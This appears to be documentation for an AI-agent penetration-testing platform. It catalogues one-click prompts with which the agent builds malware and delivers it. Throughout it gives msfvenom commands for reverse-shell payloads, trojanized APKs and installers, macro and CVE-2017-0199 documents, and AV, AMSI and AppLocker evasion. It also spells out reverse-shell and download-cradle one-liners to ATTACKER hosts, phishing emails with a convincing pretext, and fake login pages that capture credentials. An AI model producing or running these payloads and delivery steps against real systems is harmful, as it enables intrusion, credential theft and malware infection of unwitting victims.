2. Generates: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o /tmp/payload.exe`
3. Verifies: `ls -la /tmp/payload.exe && file /tmp/payload.exe`
4. Reports path + `docker cp redamon-kali:/tmp/payload.exe ./payload.exe`

##### Scenario 2: Malicious Excel Macro via Email

> **You**: "Create a malicious Excel spreadsheet with a macro and send it via email to target@example.com"

The agent:
1. Sets up handler with `windows/meterpreter/reverse_tcp`
2. Generates: `exploit/multi/fileformat/office_excel_macro` → `invoice_march.xlsm`
3. Copies from `/root/.msf4/local/invoice_march.xlsm` to `/tmp/`
4. Reads SMTP config from project settings
5. Writes Python script with `smtplib` to send the file as an attachment with a convincing pretext
6. Sends the email and reports delivery status

##### Scenario 3: PowerShell Web Delivery

> **You**: "Set up a PowerShell web delivery attack"

The agent:
1. Sets up handler with `windows/meterpreter/reverse_tcp`
2. Runs: `exploit/multi/script/web_delivery` with TARGET 2 (PSH)
3. Reports the one-liner command printed by the module
4. No file transfer needed — you deliver the one-liner through any channel

##### Scenario 4: Android APK Backdoor

> **You**: "Generate an Android APK backdoor"

The agent:
1. Sets up handler with `android/meterpreter/reverse_tcp`
2. Generates: `msfvenom -p android/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> R > /tmp/update.apk`
3. Verifies the APK was created
4. Reports path + download command

##### Scenario 5: RTF Exploit (No Macro Approval Needed)

> **You**: "Create an RTF document that doesn't require the target to enable macros"

The agent:
1. Uses Method B4: `exploit/windows/fileformat/office_word_hta` (CVE-2017-0199)
2. This exploit fires automatically when the RTF is opened — no "Enable Content" prompt
3. The module self-hosts the HTA payload on SRVHOST:SRVPORT
4. Reports the file + notes that the HTA server must stay running until the target opens the document

##### Scenario 6: AV Evasion with Encoded Payload

> **You**: "Generate a phishing payload for Windows with AV evasion"

The agent:
1. Sets up handler
2. Generates with encoding: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -e x86/shikata_ga_nai -i 5 -f exe -o /tmp/payload_encoded.exe`
3. Optionally tries template injection if the user provides a template executable
4. Verifies and reports

---

#### Quick-Start Suggestions Catalogue

When you open the AI Agent drawer and expand the **Social Engineering** template group, you see 8 collapsible sub-groups containing **118 pre-built attack suggestions**. Each suggestion is a one-click prompt that tells the agent exactly what to generate and explains how the victim triggers the payload.

Every suggestion follows the format: **"[Task] — victim triggers by [action]"**.

Below is the complete catalogue. Each entry includes the suggestion name, what the agent does, how the victim triggers it, and the **exact prompt** you can type (or click) in the AI Agent drawer.

---

##### 1. Standalone Payloads

Binary or script payloads generated with `msfvenom` that the victim executes directly. The agent generates the file, sets up the matching `exploit/multi/handler`, and reports the file path or download command.

##### Windows

**1. Meterpreter EXE (reverse_tcp)**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f exe` + handler
- **Victim triggers**: Double-clicks the `.exe` file
- **Prompt**: `Generate a Windows Meterpreter EXE payload and set up the handler — victim triggers the session by double-clicking the .exe file`

**2. Meterpreter EXE (reverse_https)**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_https -f exe` + handler
- **Victim triggers**: Runs the `.exe` — traffic is encrypted HTTPS, bypasses firewall inspection
- **Prompt**: `Generate a Windows reverse_https Meterpreter EXE payload for encrypted callback and set up the handler — victim triggers by running the .exe file`

**3. DLL reverse shell (rundll32)**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f dll` + handler
- **Victim triggers**: Runs `rundll32 payload.dll,0` in cmd
- **Prompt**: `Generate a Windows Meterpreter DLL payload (msfvenom -f dll) and set up the handler — victim triggers by running: rundll32 payload.dll,0`

**4. MSI installer backdoor**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f msi` + handler
- **Victim triggers**: Double-clicks the `.msi` — looks like a legitimate software installer
- **Prompt**: `Generate a Windows Meterpreter MSI installer payload (msfvenom -f msi) and set up the handler — victim triggers by double-clicking the .msi installer file`

**5. Windows Service EXE**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f exe-service` + handler
- **Victim triggers**: Installs it as a service via `sc create` — persists across reboots
- **Prompt**: `Generate a Windows Meterpreter service executable (msfvenom -f exe-service) and set up the handler — victim triggers by installing it as a Windows service via sc create`

**6. VBScript dropper (.vbs)**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f vbs` + handler
- **Victim triggers**: Double-clicks the `.vbs` file — no Microsoft Office required
- **Prompt**: `Generate a Windows Meterpreter VBScript payload (msfvenom -f vbs) and set up the handler — victim triggers by double-clicking the .vbs file (no Office required)`

**7. HTA-PSH standalone file**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f hta-psh` + handler
- **Victim triggers**: Double-clicks the `.hta` file — runs embedded PowerShell via mshta.exe
- **Prompt**: `Generate a Windows HTA file with embedded PowerShell payload (msfvenom -f hta-psh) and set up the handler — victim triggers by double-clicking the .hta file`

**8. Fileless PowerShell (psh-reflection)**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f psh-reflection` + handler
- **Victim triggers**: Pastes the PowerShell command into a terminal — payload runs entirely in memory
- **Prompt**: `Generate a fileless PowerShell (psh-reflection) Meterpreter payload and set up the handler — victim triggers by pasting the command into a PowerShell terminal`

**9. PowerShell Base64 one-liner**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp -f psh-cmd` + handler
- **Victim triggers**: Pastes `powershell -e <base64>` into cmd or PowerShell
- **Prompt**: `Generate a Windows Meterpreter payload as a PowerShell Base64 one-liner (msfvenom -f psh-cmd) and set up the handler — victim triggers by pasting the powershell -e command into cmd or PowerShell`

**10. SCR screensaver backdoor**
- **What the agent does**: `msfvenom -f exe` renamed to `.scr` + handler
- **Victim triggers**: Double-clicks the `.scr` file — bypasses some email attachment filters that block `.exe`
- **Prompt**: `Generate a Windows Meterpreter EXE payload renamed to .scr (screensaver) and set up the handler — victim triggers by double-clicking the .scr file (bypasses some email filters)`

**11. Batch file dropper (.bat)**
- **What the agent does**: Writes a `.bat` using `certutil` to download + execute a Meterpreter payload
- **Victim triggers**: Double-clicks the `.bat` file — certutil fetches and runs the payload silently
- **Prompt**: `Write a Windows batch file that uses certutil to download and execute a Meterpreter payload, and set up the handler — victim triggers by double-clicking the .bat file`

**12. Encrypted RC4 payload**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_tcp_rc4` + handler
- **Victim triggers**: Runs the `.exe` — network traffic is RC4-encrypted, evading network inspection
- **Prompt**: `Generate a Windows Meterpreter reverse_tcp_rc4 encrypted payload for network evasion and set up the handler — victim triggers by running the .exe file`

##### Linux

**13. Meterpreter ELF binary (reverse_tcp)**
- **What the agent does**: `msfvenom -p linux/x64/meterpreter/reverse_tcp -f elf` + handler
- **Victim triggers**: Runs `chmod +x payload.elf && ./payload.elf`
- **Prompt**: `Generate a Linux x64 Meterpreter ELF binary payload and set up the handler — victim triggers by running chmod +x payload.elf && ./payload.elf`

**14. Shell ELF binary (fallback)**
- **What the agent does**: `msfvenom -p linux/x64/shell_reverse_tcp -f elf` + handler
- **Victim triggers**: Executes `./payload.elf` — basic shell (no Meterpreter features)
- **Prompt**: `Generate a Linux x64 basic shell ELF binary (linux/x64/shell_reverse_tcp) and set up the handler — victim triggers by executing ./payload.elf`

**15. Shared object .so (LD_PRELOAD)**
- **What the agent does**: `msfvenom -p linux/x64/meterpreter/reverse_tcp -f elf-so` + handler
- **Victim triggers**: Any program loads it via `LD_PRELOAD=./payload.so /usr/bin/id` — hijacks any program
- **Prompt**: `Generate a Linux Meterpreter shared object (msfvenom -f elf-so) and set up the handler — victim triggers when any program loads the .so via LD_PRELOAD=./payload.so`

**16. Bash reverse shell one-liner**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_bash` + handler
- **Victim triggers**: Pastes the bash one-liner into a terminal
- **Prompt**: `Generate a bash reverse shell one-liner (cmd/unix/reverse_bash) and set up the handler — victim triggers by pasting the one-liner into a bash terminal`

**17. Bash /dev/tcp reverse shell**
- **What the agent does**: Generates `/bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1` + handler
- **Victim triggers**: Pastes into a bash terminal — uses only bash built-ins, no external tools
- **Prompt**: `Generate a bash /dev/tcp reverse shell one-liner and set up the handler — victim triggers by pasting /bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1 into a terminal`

**18. Python reverse shell one-liner**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_python` + handler
- **Victim triggers**: Pastes the `python -c '...'` command into a terminal
- **Prompt**: `Generate a Python reverse shell one-liner (cmd/unix/reverse_python) and set up the handler — victim triggers by pasting the python command into a terminal`

**19. Perl reverse shell one-liner**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_perl` + handler
- **Victim triggers**: Pastes the `perl -e '...'` command into a terminal
- **Prompt**: `Generate a Perl reverse shell one-liner (cmd/unix/reverse_perl) and set up the handler — victim triggers by pasting the perl command into a terminal`

**20. Netcat reverse shell**
- **What the agent does**: Generates `nc -e /bin/sh ATTACKER 4444` + handler
- **Victim triggers**: Runs the `nc` command — requires netcat-traditional (with `-e` flag)
- **Prompt**: `Generate a netcat reverse shell command and set up the handler — victim triggers by running nc -e /bin/sh ATTACKER 4444 in a terminal`

**21. Socat encrypted reverse shell**
- **What the agent does**: Generates a socat + OpenSSL command + matching listener
- **Victim triggers**: Runs the `socat` command — connection is SSL-encrypted end-to-end
- **Prompt**: `Generate a socat reverse shell with OpenSSL encryption and set up the listener — victim triggers by running the socat command that connects back encrypted`

**22. OpenSSL encrypted reverse shell**
- **What the agent does**: Generates `mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client` + listener
- **Victim triggers**: Pastes the command — encrypted shell using only OpenSSL (pre-installed on most Linux)
- **Prompt**: `Generate an OpenSSL reverse shell one-liner (mkfifo + openssl s_client) and set up the listener — victim triggers by pasting the command into a terminal`

**23. C compiled reverse shell**
- **What the agent does**: Writes C source → compiles with `gcc` in kali_shell → handler
- **Victim triggers**: Runs the compiled binary `./payload` — static binary, no runtime dependencies
- **Prompt**: `Write a C reverse shell, compile it with gcc in kali_shell, and set up the handler — victim triggers by running the compiled binary ./payload`

**24. Go compiled reverse shell**
- **What the agent does**: Writes Go source → compiles with `go build` in kali_shell → handler
- **Victim triggers**: Runs the compiled binary `./payload` — single portable binary
- **Prompt**: `Write a Go reverse shell, compile it with go build in kali_shell, and set up the handler — victim triggers by running the compiled binary ./payload`

##### macOS

**25. Meterpreter Mach-O binary (reverse_tcp)**
- **What the agent does**: `msfvenom -p osx/x64/meterpreter/reverse_tcp -f macho` + handler
- **Victim triggers**: Runs `chmod +x payload && ./payload` in Terminal
- **Prompt**: `Generate a macOS Mach-O Meterpreter reverse_tcp payload and set up the handler — victim triggers by running chmod +x payload && ./payload in Terminal`

**26. Mach-O reverse_https (encrypted)**
- **What the agent does**: `msfvenom -p osx/x64/meterpreter/reverse_https -f macho` + handler
- **Victim triggers**: Executes the binary — encrypted HTTPS callback bypasses firewall
- **Prompt**: `Generate a macOS Mach-O Meterpreter reverse_https payload for encrypted callback and set up the handler — victim triggers by executing the binary in Terminal`

**27. Python reverse shell (Gatekeeper bypass)**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_python` + handler
- **Victim triggers**: Pastes the python command into Terminal — bypasses Gatekeeper (no binary to quarantine)
- **Prompt**: `Generate a macOS Python reverse shell one-liner (cmd/unix/reverse_python) and set up the handler — victim triggers by pasting the python command into Terminal (bypasses Gatekeeper)`

**28. Bash reverse shell one-liner**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_bash` + handler
- **Victim triggers**: Pastes the command into Terminal
- **Prompt**: `Generate a macOS bash reverse shell one-liner (cmd/unix/reverse_bash) and set up the handler — victim triggers by pasting the command into Terminal`

**29. Perl reverse shell one-liner**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_perl` + handler
- **Victim triggers**: Pastes the perl command into Terminal — Perl ships with macOS
- **Prompt**: `Generate a Perl reverse shell one-liner for macOS and set up the handler — victim triggers by pasting the perl command into Terminal (Perl ships with macOS)`

**30. AppleScript dropper**
- **What the agent does**: Generates `osascript -e 'do shell script "curl ... | bash"'` + handler
- **Victim triggers**: Pastes the osascript command into Terminal or runs a `.scpt` file
- **Prompt**: `Generate a macOS AppleScript one-liner (osascript -e) and set up the handler — victim triggers by pasting the osascript command into Terminal or running a .scpt file`

##### Android

**31. Meterpreter APK backdoor**
- **What the agent does**: `msfvenom -p android/meterpreter/reverse_tcp R > payload.apk` + handler
- **Victim triggers**: Installs and opens the APK on their device
- **Prompt**: `Generate an Android APK backdoor with android/meterpreter/reverse_tcp and set up the handler — victim triggers by installing and opening the APK on their device`

**32. Trojanized APK (injected into legit app)**
- **What the agent does**: `msfvenom -p android/meterpreter/reverse_tcp -x legit.apk R > trojan.apk` + handler
- **Victim triggers**: Installs what looks like a normal app — payload is embedded inside
- **Prompt**: `Generate an Android APK payload embedded into a legitimate APK (msfvenom -x) and set up the handler — victim triggers by installing the trojanized app`

**33. APK with reverse_https (encrypted)**
- **What the agent does**: `msfvenom -p android/meterpreter/reverse_https` + handler
- **Victim triggers**: Installs and opens the APK — callback is encrypted HTTPS
- **Prompt**: `Generate an Android reverse_https APK payload for encrypted callback and set up the handler — victim triggers by installing and opening the APK`

**34. Staged APK (smaller download)**
- **What the agent does**: `msfvenom -p android/meterpreter/reverse_tcp` (staged) + handler
- **Victim triggers**: Installs the smaller APK — it downloads the full Meterpreter stage on connect
- **Prompt**: `Generate a staged Android APK (android/meterpreter/reverse_tcp) and set up the handler — victim triggers by installing the smaller APK which then downloads the full payload`

##### Cross-Platform

**35. Python Meterpreter (cross-platform)**
- **What the agent does**: `msfvenom -p python/meterpreter/reverse_tcp -f raw` + handler
- **Victim triggers**: Runs `python payload.py` on Windows, Linux, or macOS
- **Prompt**: `Generate a cross-platform Python Meterpreter payload (python/meterpreter/reverse_tcp) and set up the handler — victim triggers by running python payload.py on any OS`

**36. Python HTTPS Meterpreter (encrypted)**
- **What the agent does**: `msfvenom -p python/meterpreter/reverse_https -f raw` + handler
- **Victim triggers**: Runs the `.py` script on any OS — encrypted HTTPS callback
- **Prompt**: `Generate a cross-platform Python reverse_https Meterpreter payload and set up the handler — victim triggers by running the .py script on any OS with Python`

**37. Java JAR backdoor**
- **What the agent does**: `msfvenom -p java/meterpreter/reverse_tcp -f jar` + handler
- **Victim triggers**: Runs `java -jar payload.jar` on any OS with Java
- **Prompt**: `Generate a Java JAR Meterpreter payload (java/meterpreter/reverse_tcp -f jar) and set up the handler — victim triggers by running java -jar payload.jar on any OS with Java`

**38. Java WAR backdoor (Tomcat / JBoss)**
- **What the agent does**: `msfvenom -p java/meterpreter/reverse_tcp -f war` + handler
- **Victim triggers**: Deploys the `.war` on a Tomcat/JBoss server — triggers when a request hits the endpoint
- **Prompt**: `Generate a Java WAR Meterpreter backdoor and set up the handler — victim triggers when the .war is deployed on a Tomcat/JBoss server and a request hits the endpoint`

**39. PHP Meterpreter (.php file)**
- **What the agent does**: `msfvenom -p php/meterpreter_reverse_tcp -f raw` + handler
- **Victim triggers**: Uploads the `.php` file to a web server — triggers when accessed via browser
- **Prompt**: `Generate a PHP Meterpreter payload (php/meterpreter_reverse_tcp -f raw) and set up the handler — victim triggers when the .php file is accessed via the web server`

**40. JSP web shell (Java servers)**
- **What the agent does**: Generates a JSP reverse shell via `execute_code` + handler
- **Victim triggers**: Deploys the `.jsp` on a Tomcat/Java app server — triggers when the URL is accessed
- **Prompt**: `Generate a JSP reverse shell payload via execute_code and set up the handler — victim triggers when the .jsp file is accessed on a Tomcat/Java app server`

**41. ASPX Meterpreter (IIS / .NET)**
- **What the agent does**: `msfvenom -p windows/meterpreter_reverse_tcp -f aspx` + handler
- **Victim triggers**: Uploads the `.aspx` to an IIS/.NET web server — triggers when accessed
- **Prompt**: `Generate an ASPX Meterpreter payload (msfvenom -f aspx) and set up the handler — victim triggers when the .aspx file is accessed on an IIS/.NET web server`

**42. Perl reverse shell (cross-platform)**
- **What the agent does**: `msfvenom -p cmd/unix/reverse_perl -f raw` + handler
- **Victim triggers**: Pastes the command into a terminal on any OS with Perl installed
- **Prompt**: `Generate a Perl reverse shell one-liner (cmd/unix/reverse_perl) and set up the handler — victim triggers by pasting the command into a terminal on any OS with Perl`

---

##### 2. Malicious Documents

Weaponized Office, PDF, RTF, or shortcut files generated via Metasploit fileformat modules. Output is saved to `/root/.msf4/local/` and copied to `/tmp/` by the agent.

**43. Word macro document (VBA)**
- **What the agent does**: `exploit/multi/fileformat/office_word_macro` + handler
- **Victim triggers**: Opens the `.docm` and clicks "Enable Macros"
- **Prompt**: `Create a malicious Word document with a VBA macro payload and set up the handler — victim triggers by opening the .docm file and clicking "Enable Macros"`

**44. Excel macro spreadsheet (VBA)**
- **What the agent does**: `exploit/multi/fileformat/office_excel_macro` + handler
- **Victim triggers**: Opens the `.xlsm` and clicks "Enable Content"
- **Prompt**: `Create a weaponized Excel spreadsheet with a macro payload and set up the handler — victim triggers by opening the .xlsm file and clicking "Enable Content"`

**45. PDF exploit (Adobe Reader)**
- **What the agent does**: `exploit/windows/fileformat/adobe_pdf_embedded_exe` + handler
- **Victim triggers**: Opens the `.pdf` in Adobe Reader
- **Prompt**: `Generate a trojanized PDF file with an embedded payload and set up the handler — victim triggers by opening the .pdf file in Adobe Reader`

**46. RTF exploit (CVE-2017-0199)**
- **What the agent does**: `exploit/windows/fileformat/office_word_hta` + handler
- **Victim triggers**: Opens the `.rtf` — payload fires automatically (no macro prompt), fetches an HTA from attacker
- **Prompt**: `Create a malicious RTF document exploiting CVE-2017-0199 and set up the handler — victim triggers by opening the .rtf file which auto-fetches an HTA payload`

**47. LNK shortcut file**
- **What the agent does**: `exploit/windows/fileformat/lnk_shortcut_ftype_append` + handler
- **Victim triggers**: Double-clicks the `.lnk` shortcut
- **Prompt**: `Generate a malicious Windows shortcut (LNK file) with a reverse shell payload and set up the handler — victim triggers by double-clicking the .lnk shortcut`

**48. DDE attack (macro-less Office)**
- **What the agent does**: Generates a `.docx` with DDE field code via `execute_code` + handler
- **Victim triggers**: Opens the `.docx` and clicks "Yes" on the DDE update prompt — no macros required
- **Prompt**: `Create a Word document using DDE field code to execute a reverse shell and set up the handler — victim triggers by opening the .docx and clicking "Yes" on the DDE prompt (no macros needed)`

---

##### 3. Web Delivery (Fileless)

Host a payload on the attacker's web server and generate a one-liner the victim pastes into a terminal. The payload runs in memory — no file touches disk. Uses `exploit/multi/script/web_delivery` or `exploit/windows/misc/hta_server`.

##### Windows

**49. PowerShell web delivery**
- **What the agent does**: `web_delivery TARGET 2` (PSH) + handler
- **Victim triggers**: Pastes the generated PowerShell one-liner into cmd or PowerShell
- **Prompt**: `Set up a PowerShell web delivery attack (exploit/multi/script/web_delivery TARGET 2) — victim triggers by pasting the generated PowerShell one-liner into cmd or PowerShell`

**50. Regsvr32 AppLocker bypass**
- **What the agent does**: `web_delivery TARGET 3` + handler
- **Victim triggers**: Runs the `regsvr32` one-liner — bypasses AppLocker policy restrictions
- **Prompt**: `Set up a Regsvr32 web delivery attack (exploit/multi/script/web_delivery TARGET 3) — victim triggers by running the regsvr32 one-liner which bypasses AppLocker restrictions`

**51. pubprn script bypass**
- **What the agent does**: `web_delivery TARGET 4` + handler
- **Victim triggers**: Runs the `pubprn.vbs` one-liner — bypasses Windows script execution policies
- **Prompt**: `Set up a pubprn web delivery attack (exploit/multi/script/web_delivery TARGET 4) — victim triggers by running the pubprn.vbs one-liner which bypasses script execution policies`

**52. SyncAppvPublishing bypass**
- **What the agent does**: `web_delivery TARGET 5` + handler
- **Victim triggers**: Runs the one-liner — bypasses Windows App-V application restrictions
- **Prompt**: `Set up a SyncAppvPublishingServer web delivery (exploit/multi/script/web_delivery TARGET 5) — victim triggers by running the one-liner which bypasses Windows App-V restrictions`

**53. PSH Binary web delivery**
- **What the agent does**: `web_delivery TARGET 6` + handler
- **Victim triggers**: Pastes the PowerShell one-liner which downloads and runs a binary payload
- **Prompt**: `Set up a PSH Binary web delivery (exploit/multi/script/web_delivery TARGET 6) — victim triggers by pasting the PowerShell one-liner that downloads and executes a binary payload`

**54. HTA delivery server**
- **What the agent does**: `exploit/windows/misc/hta_server` on SRVPORT 8080 + handler
- **Victim triggers**: Visits the HTA URL in their browser and clicks "Run"
- **Prompt**: `Create an HTA delivery server (exploit/windows/misc/hta_server) on port 8080 — victim triggers by visiting the HTA URL in their browser and clicking "Run"`

##### Linux / macOS

**55. Python web delivery (Linux)**
- **What the agent does**: `web_delivery TARGET 0` + handler
- **Victim triggers**: Linux victim pastes the generated `python` one-liner into a terminal
- **Prompt**: `Set up a Python web delivery attack (exploit/multi/script/web_delivery TARGET 0) — Linux victim triggers by pasting the generated python one-liner into a terminal`

**56. Python web delivery (macOS)**
- **What the agent does**: `web_delivery TARGET 0` + handler
- **Victim triggers**: macOS victim pastes the generated `python` one-liner into Terminal
- **Prompt**: `Set up a Python web delivery attack (exploit/multi/script/web_delivery TARGET 0) — macOS victim triggers by pasting the generated python one-liner into Terminal`

##### Cross-Platform

**57. Python web delivery (any OS)**
- **What the agent does**: `web_delivery TARGET 0` + handler
- **Victim triggers**: Pastes the `python` one-liner into a terminal on any OS with Python
- **Prompt**: `Set up a Python web delivery attack (exploit/multi/script/web_delivery TARGET 0) — victim triggers by pasting the python one-liner into a terminal on any OS with Python`

**58. PHP web delivery (web servers)**
- **What the agent does**: `web_delivery TARGET 1` + handler
- **Victim triggers**: Executes the PHP one-liner on a web server running PHP
- **Prompt**: `Set up a PHP web delivery attack (exploit/multi/script/web_delivery TARGET 1) — victim triggers when the PHP one-liner is executed on a compromised web server`

**59. HTA server + email link combo**
- **What the agent does**: `hta_server` on port 8080 + sends URL via phishing email (requires chisel tunnel)
- **Victim triggers**: Clicks the email link → browser opens the HTA → victim clicks "Run"
- **Prompt**: `Set up an HTA delivery server on port 8080 (requires chisel tunnel) and send the URL via phishing email — victim triggers by clicking the email link and opening the HTA in their browser`

---

##### 4. LOLBin & Bypass Techniques

Windows "Living-off-the-Land Binaries" — one-liners that use legitimate Windows system tools to download and execute payloads. These bypass application whitelisting (AppLocker), script execution policies, and some AV solutions because they use trusted Microsoft-signed binaries.

**60. MSHTA URL execution**
- **What the agent does**: Sets up HTA payload server + generates `mshta http://...` one-liner
- **Victim triggers**: Runs `mshta http://ATTACKER:8080/payload.hta` in cmd — no file download
- **Prompt**: `Set up an HTA payload server and generate a mshta one-liner — victim triggers by running mshta http://ATTACKER:8080/payload.hta in cmd (no file download needed)`

**61. Certutil download cradle**
- **What the agent does**: Generates EXE + hosts it + crafts certutil one-liner
- **Victim triggers**: Runs `certutil -urlcache -split -f http://ATTACKER/payload.exe && payload.exe`
- **Prompt**: `Generate a Meterpreter EXE, host it via web delivery, and craft a certutil one-liner — victim triggers by running certutil -urlcache -split -f http://ATTACKER/payload.exe && payload.exe`

**62. Bitsadmin download**
- **What the agent does**: Generates EXE + hosts it + crafts bitsadmin one-liner
- **Victim triggers**: Runs `bitsadmin /transfer job http://ATTACKER/payload.exe c:\payload.exe`
- **Prompt**: `Generate a Meterpreter EXE, host it via web delivery, and craft a bitsadmin one-liner — victim triggers by running bitsadmin /transfer job http://ATTACKER/payload.exe c:\\payload.exe`

**63. PowerShell IEX cradle**
- **What the agent does**: Sets up web delivery server + generates IEX one-liner
- **Victim triggers**: Runs `IEX(New-Object Net.WebClient).DownloadString("http://...")` in PowerShell
- **Prompt**: `Set up a web delivery server and generate a PowerShell IEX cradle — victim triggers by running IEX(New-Object Net.WebClient).DownloadString("http://ATTACKER/payload") in PowerShell`

**64. WMIC process create**
- **What the agent does**: Generates Base64 PowerShell payload
- **Victim triggers**: Runs `wmic process call create "powershell -e BASE64"` in cmd
- **Prompt**: `Generate a Base64-encoded PowerShell payload — victim triggers by running wmic process call create "powershell -e BASE64_PAYLOAD" in cmd`

**65. Regsvr32 SCT scriptlet**
- **What the agent does**: Generates `.sct` COM scriptlet via `execute_code` + hosts it
- **Victim triggers**: Runs `regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll` — bypasses AppLocker
- **Prompt**: `Generate a COM scriptlet (.sct) file via execute_code and host it — victim triggers by running regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll (bypasses AppLocker)`

**66. MSBuild inline task (.xml)**
- **What the agent does**: Generates XML file with embedded C# shellcode via `execute_code`
- **Victim triggers**: Runs `MSBuild.exe payload.xml` — bypasses AppLocker (.xml is not a blocked extension)
- **Prompt**: `Generate an MSBuild inline task XML file with embedded C# Meterpreter shellcode via execute_code — victim triggers by running MSBuild.exe payload.xml (bypasses AppLocker)`

**67. Windows Script Host (.wsf)**
- **What the agent does**: Generates `.wsf` file wrapping JScript/VBScript payload
- **Victim triggers**: Double-clicks the `.wsf` file — executes via trusted `wscript.exe`
- **Prompt**: `Generate a Windows Script Host file (.wsf) wrapping a payload via execute_code — victim triggers by double-clicking the .wsf file which runs via wscript.exe`

---

##### 5. Evasion & Encoding

Techniques to modify payload signatures and evade antivirus detection. Uses msfvenom encoders, packers, custom templates, and in-memory execution techniques.

##### Windows

**68. Encoded EXE (shikata_ga_nai)**
- **What the agent does**: `msfvenom -e x86/shikata_ga_nai -i 5 -f exe` + handler
- **Victim triggers**: Double-clicks the encoded `.exe` — polymorphic encoding changes the signature each generation
- **Prompt**: `Generate a Windows Meterpreter EXE encoded with shikata_ga_nai (5 iterations) for AV evasion and set up the handler — victim triggers by double-clicking the encoded .exe`

**69. Multi-encode chain (shikata + countdown)**
- **What the agent does**: Pipes payload through `x86/shikata_ga_nai` then `x86/countdown`
- **Victim triggers**: Runs the multi-encoded `.exe` — two encoding layers make static analysis harder
- **Prompt**: `Generate a Windows Meterpreter EXE with chained encoding (shikata_ga_nai + countdown) and set up the handler — victim triggers by running the multi-encoded .exe`

**70. XOR encoded payload**
- **What the agent does**: `msfvenom -e x86/xor -f exe` + handler
- **Victim triggers**: Runs the encoded `.exe` — XOR encoding avoids basic signature detection
- **Prompt**: `Generate a Windows Meterpreter EXE encoded with x86/xor for signature evasion and set up the handler — victim triggers by running the encoded .exe file`

**71. Alpha_mixed alphanumeric shellcode**
- **What the agent does**: `msfvenom -e x86/alpha_mixed` + handler
- **Victim triggers**: Executes the shellcode — only uses alphanumeric characters (A-Za-z0-9), useful for restricted input exploits
- **Prompt**: `Generate a Windows Meterpreter payload encoded with x86/alpha_mixed and set up the handler — victim triggers by executing the alphanumeric shellcode (useful for restricted character set exploits)`

**72. Custom template EXE (-x inject)**
- **What the agent does**: `msfvenom -x legit.exe -k` to inject payload into a legitimate executable
- **Victim triggers**: Runs what looks like a normal application — payload executes alongside the legitimate program
- **Prompt**: `Generate a Meterpreter payload injected into a legitimate EXE (msfvenom -x legit.exe -k) and set up the handler — victim triggers by running what looks like a normal application`

**73. UPX packed EXE**
- **What the agent does**: Generates EXE then runs `upx --best payload.exe`
- **Victim triggers**: Runs the packed `.exe` — UPX compression changes the binary signature
- **Prompt**: `Generate a Windows Meterpreter EXE and pack it with UPX for signature evasion, then set up the handler — victim triggers by running the packed .exe file`

**74. AMSI bypass + PowerShell payload**
- **What the agent does**: Writes PowerShell script via `execute_code` that disables AMSI before loading shellcode
- **Victim triggers**: Pastes the script into PowerShell — AMSI bypass prevents Windows Defender from scanning the in-memory payload
- **Prompt**: `Write a PowerShell script that bypasses AMSI before loading Meterpreter shellcode and set up the handler — victim triggers by pasting the script into a PowerShell terminal`

**75. HTTPS with custom SSL cert**
- **What the agent does**: `msfvenom -p windows/meterpreter/reverse_https` + handler with `HandlerSSLCert`
- **Victim triggers**: Runs the payload — callback traffic looks like legitimate HTTPS with a custom certificate
- **Prompt**: `Generate a Meterpreter reverse_https payload with a custom SSL certificate and set up the handler — victim triggers by running the payload which connects back over trusted-looking HTTPS`

##### Linux / macOS

**76. Encoded ELF (x64/xor)**
- **What the agent does**: `msfvenom -e x64/xor -f elf` + handler
- **Victim triggers**: Runs `chmod +x && ./payload.elf`
- **Prompt**: `Generate a Linux ELF payload encoded with x64/xor for AV evasion and set up the handler — victim triggers by running chmod +x && ./payload.elf`

**77. Encoded Mach-O (x64/xor)**
- **What the agent does**: `msfvenom -e x64/xor -f macho` + handler
- **Victim triggers**: Executes the encoded binary in Terminal
- **Prompt**: `Generate a macOS Mach-O Meterpreter payload encoded with x64/xor and set up the handler — victim triggers by executing the encoded binary in Terminal`

##### Android

**78. Encoded APK (shikata_ga_nai)**
- **What the agent does**: `msfvenom -e x86/shikata_ga_nai` + APK generation + handler
- **Victim triggers**: Installs and opens the encoded APK
- **Prompt**: `Generate an Android APK payload encoded with x86/shikata_ga_nai for AV evasion and set up the handler — victim triggers by installing and opening the encoded APK`

##### Advanced

**79. Staged dropper + web delivery**
- **What the agent does**: Writes a small Python/bash dropper via `execute_code` that fetches the real payload from web delivery
- **Victim triggers**: Runs the dropper script → it downloads and executes the second-stage Meterpreter payload
- **Prompt**: `Write a small Python/bash dropper script that fetches the real Meterpreter payload from the web delivery server — victim triggers by running the dropper which downloads and executes the second-stage payload`

---

##### 6. Credential Harvesting

Fake login pages and social engineering pages served via Python HTTP server on port 8080 inside the kali-sandbox container. **Requires chisel tunnel** (which forwards both port 4444 for reverse shells and port 8080 for web serving). Does not work with ngrok (only port 4444 is tunneled).

**80. Fake login page (generic)**
- **What the agent does**: Writes + serves a fake HTML login form on port 8080 via `execute_code` that captures POSTed credentials
- **Victim triggers**: Visits the URL and submits their username/password
- **Prompt**: `Write and serve a fake HTML login page on port 8080 via execute_code that captures credentials — victim triggers by visiting the URL and submitting their username/password`

**81. Fake Office 365 login**
